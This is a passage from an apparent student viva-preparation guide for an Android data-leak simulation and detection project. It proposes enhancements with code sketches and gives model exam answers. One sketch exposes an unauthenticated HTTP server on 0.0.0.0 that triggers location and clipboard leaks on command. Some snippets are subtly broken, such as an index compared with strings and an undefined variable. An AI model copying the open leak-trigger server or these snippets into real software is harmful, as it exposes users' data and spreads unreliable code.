- Central dashboard: See leaks from 100+ devices
- Aggregated analytics: "50 devices leaked location this week"
- Remote management: Push policy updates
- Threat intelligence: Share malicious app signatures
- Compliance reports: Export for audits

**API Example:**
```kotlin
// Upload leak to cloud
FirebaseFirestore.getInstance()
    .collection("organizations/company_a/leaks")
    .add(leakEvent)
    .addOnSuccessListener { 
        Log.d("Cloud", "Leak synced to cloud")
    }
```

**Cost:** ~$50/month for 1000 devices (Firebase free tier)

**Implementation Time:** 6-8 weeks

---

#### 5. **Automated Malware Signature Database**

**Current Limitation:** Can't identify which apps are known malware

**Enhancement:**
- Integrate VirusTotal API
- Check app signatures against malware databases
- Download threat intelligence feeds

```kotlin
fun checkAppReputation(packageName: String) {
    val apiKey = "your_virustotal_key"
    val response = okHttpClient.newCall(
        Request.Builder()
            .url("https://www.virustotal.com/api/v3/files/$packageHash")
            .header("x-apikey", apiKey)
            .build()
    ).execute()
    
    val json = JSONObject(response.body!!.string())
    val maliciousCount = json.getJSONObject("data")
        .getJSONObject("attributes")
        .getJSONObject("last_analysis_stats")
        .getInt("malicious")
    
    if (maliciousCount > 5) {
        // Flag as known malware
        showHighPriorityAlert()
    }
}
```

**Benefits:**
- Instant identification of known threats
- Leverage community intelligence
- Automatic updates to threat database

**Implementation Time:** 2 weeks

---

#### 6. **Network Over WiFi (Remove USB Dependency)**

**Current Limitation:** Remote control requires USB cable

**Enhancement:**
```python
# Server discovers devices on same WiFi
import socket
from zeroconf import ServiceBrowser, Zeroconf

class DeviceDiscovery:
    def __init__(self):
        self.zeroconf = Zeroconf()
        ServiceBrowser(self.zeroconf, "_leakyapp._tcp.local.", self)
    
    def add_service(self, zeroconf, service_type, name):
        info = zeroconf.get_service_info(service_type, name)
        device_ip = socket.inet_ntoa(info.addresses[0])
        # Send commands over HTTP instead of ADB
```

**Android Side:**
```kotlin
// Expose HTTP server on device
class CommandServer : NanoHTTPD("0.0.0.0", 8080) {
    override fun serve(session: IHTTPSession): Response {
        val command = session.parms["command"]
        when (command) {
            "send_location" -> triggerLocationLeak()
            "send_clipboard" -> triggerClipboardLeak()
        }
        return newFixedLengthResponse(Response.Status.OK, "text/plain", "OK")
    }
}
```

**Benefits:**
- No USB cables needed
- Control devices remotely (same network)
- Easier bulk testing

**Security:** Add authentication token, HTTPS

**Implementation Time:** 3-4 weeks

---

### Long-Term Enhancements (6-12 months)

#### 7. **Deep Learning for Content Analysis**

**Use Case:** Detect if uploaded photos contain sensitive information

**Implementation:**
```python
from tensorflow.keras.applications import MobileNetV2
from tensorflow.keras.models import load_model

# Pre-trained model fine-tuned on sensitive content
model = load_model('sensitive_image_classifier.h5')

def analyze_uploaded_image(image_bytes):
    img = preprocess_image(image_bytes)
    predictions = model.predict(img)
    
    # Classes: document, credit_card, id_card, passport, screenshot, etc.
    top_class = np.argmax(predictions)
    confidence = predictions[0][top_class]
    
    if top_class in ['credit_card', 'id_card', 'passport'] and confidence > 0.8:
        return "HIGHLY_SENSITIVE"
    elif top_class == 'screenshot':
        # OCR to detect text in screenshot
        text = pytesseract.image_to_string(img)
        if contains_pii(text):
            return "SENSITIVE"
    
    return "NORMAL"
```

**Benefits:**
- Detect leaks of driver's licenses, credit cards
- OCR screenshots to find passwords
- Face detection (privacy violation)

**Tools:**
- TensorFlow Lite
- ML Kit (Google)
- Tesseract OCR

**Dataset:** 10,000+ labeled images

**Implementation Time:** 8-12 weeks

---

#### 8. **Cross-Platform Support**

**Expand beyond Android:**

**iOS Version:**
- Use Network Extension framework (similar to VPN Service)
- Limited by Apple's sandbox restrictions
- Requires MDM (Mobile Device Management) for enterprise

**Desktop Agents:**
- Windows: WinPcap / Npcap for packet capture
- macOS: Little Snitch-style network monitor
- Linux: iptables / netfilter hooks

**Unified Dashboard:**
- Monitor Android, iOS, Windows, macOS from one interface
- Consistent API across platforms

**Implementation Time:** 6+ months (full cross-platform)

---

#### 9. **Regulatory Compliance Reporting**

**For Enterprise Use:**

**GDPR Compliance:**
```kotlin
class GDPRReporter {
    fun generateComplianceReport(startDate: Date, endDate: Date): PDFDocument {
        val leaks = repository.getLeaksInRange(startDate, endDate)
        
        return PDFDocument().apply {
            addSection("Data Processing Activities")
            addSection("Third-Party Data Transfers")  // Leaked to which domains?
            addSection("User Consent Status")
            addSection("Data Breach Incidents")       // Unauthorized leaks
            addSection("Right to be Forgotten")       // Deleted user data?
        }
    }
}
```

**Features:**
- Auto-generate compliance reports
- Audit trail (who accessed what, when)
- Data retention policies
- Incident response workflows

**Implementation Time:** 4-6 weeks

---

#### 10. **Blockchain for Tamper-Proof Logs**

**Problem:** Malware could delete its tracks from database

**Solution:** Store leak hashes on blockchain

```kotlin
fun logToBlockchain(leakEvent: LeakEvent) {
    val hash = sha256(leakEvent.toString())
    
    // Submit to Ethereum / Hyperledger
    val transaction = web3j.ethSendTransaction(
        Transaction.createFunctionCallTransaction(
            from = myAddress,
            to = contractAddress,
            data = encodeFunctionCall("logLeak", hash)
        )
    ).send()
    
    // Now leak record is immutable
    leakEvent.blockchainTxHash = transaction.transactionHash
    repository.update(leakEvent)
}
```

**Benefits:**
- Forensic evidence (can't be tampered)
- Proof of when leak occurred
- Chain of custody for legal cases

**Cost:** Gas fees (~$0.10 per transaction on Ethereum L2)

**Implementation Time:** 3-4 weeks

---

### Summary Table: All Enhancements

| Enhancement | Priority | Difficulty | Time | Impact |
|-------------|----------|------------|------|--------|
| VPN Service | High | Hard | 3 weeks | Detect real malware |
| Machine Learning | High | Medium | 6 weeks | Reduce false positives |
| Accessibility Service | Medium | Easy | 2 weeks | UI monitoring |
| Cloud Backend | High | Medium | 8 weeks | Enterprise scalability |
| Malware Database | Medium | Easy | 2 weeks | Threat intelligence |
| WiFi Control | Low | Medium | 4 weeks | Better UX |
| Deep Learning | Medium | Hard | 12 weeks | Content analysis |
| Cross-Platform | Low | Very Hard | 24 weeks | Broader coverage |
| Compliance Reporting | Low | Easy | 6 weeks | Enterprise feature |
| Blockchain Logs | Very Low | Medium | 4 weeks | Forensics |

---

### Quick Viva Answers:

**Q: "What are 3 main future enhancements you'd prioritize?"**

**Answer:**
"The three most impactful enhancements would be:

1. **VPN Service for network interception** - This would allow us to detect actual malware that doesn't cooperate, making the system production-ready rather than just educational.

2. **Machine Learning for anomaly detection** - Instead of rule-based detection, we'd use ML to learn patterns of benign vs malicious behavior, reducing false positives and adapting to new threats.

3. **Cloud backend for centralized monitoring** - For enterprise deployment, organizations need to monitor hundreds or thousands of devices from a single dashboard, with aggregated analytics and threat intelligence sharing.

Each of these addresses a core limitation: VPN enables real detection, ML improves accuracy, and cloud enables scale."

---

**Q: "How would you implement ML-based detection?"**

**Answer:**
"We'd collect a training dataset of labeled app behaviors:
- Features: upload frequency, data size, time of day, user interaction context, destination reputation
- Labels: benign (legitimate app functions) vs malicious (actual data theft)

Train a Random Forest or Neural Network model on this dataset, then deploy it using TensorFlow Lite for on-device inference. The model would score each leak event with a probability of being malicious, allowing us to prioritize alerts and reduce false positives.

We'd also implement continuous learning - as users mark alerts as false positives or true threats, we'd retrain the model to improve accuracy over time."

---

**Q: "Why blockchain for logs?"**

**Answer:**
"Blockchain provides tamper-proof audit trails. If malware gains root access to the device, it could delete its leak records from the SQLite database. By storing cryptographic hashes of leak events on a blockchain, we create an immutable record that can't be altered, even by the malware itself.

This is particularly valuable for forensic investigations or legal proceedings where we need to prove that a leak occurred at a specific time. The blockchain timestamp acts as irrefutable evidence.

However, this is a low-priority enhancement because it adds complexity and cost (gas fees), and is only necessary for high-security scenarios like financial institutions or government deployments."

---

## Summary: 30-Second Elevator Pitch

"We built a two-app Android system to demonstrate and detect data leaks. The **Leaky App** simulates malicious behavior by stealing location, clipboard, and photos, then sending them to an external server. The **Monitor App** detects these leaks in real-time using Android broadcasts, stores them in a Room database, and alerts the user. We added a **Flask web dashboard** that lets testers remotely trigger leaks on multiple phones simultaneously via ADB. This creates a complete educational platform for understanding mobile privacy threats and detection mechanisms."

---

## Key Takeaways for Viva

1. **Know the flow** - Be able to trace any leak from button click to database storage
2. **Explain technologies** - Understand WHY each tool was chosen (Room vs raw SQLite, OkHttp vs HttpURLConnection)
3. **Acknowledge limitations** - Self-reporting is unrealistic; discuss production alternatives
4. **Emphasize learning** - This is educational, not a final product
5. **Future scope** - Always have ideas for improvements (ML, VPN interception, cloud backend)
6. **Prioritize enhancements** - VPN Service, Machine Learning, Cloud Backend are the top 3

---

**Good luck with your viva! 🎓**
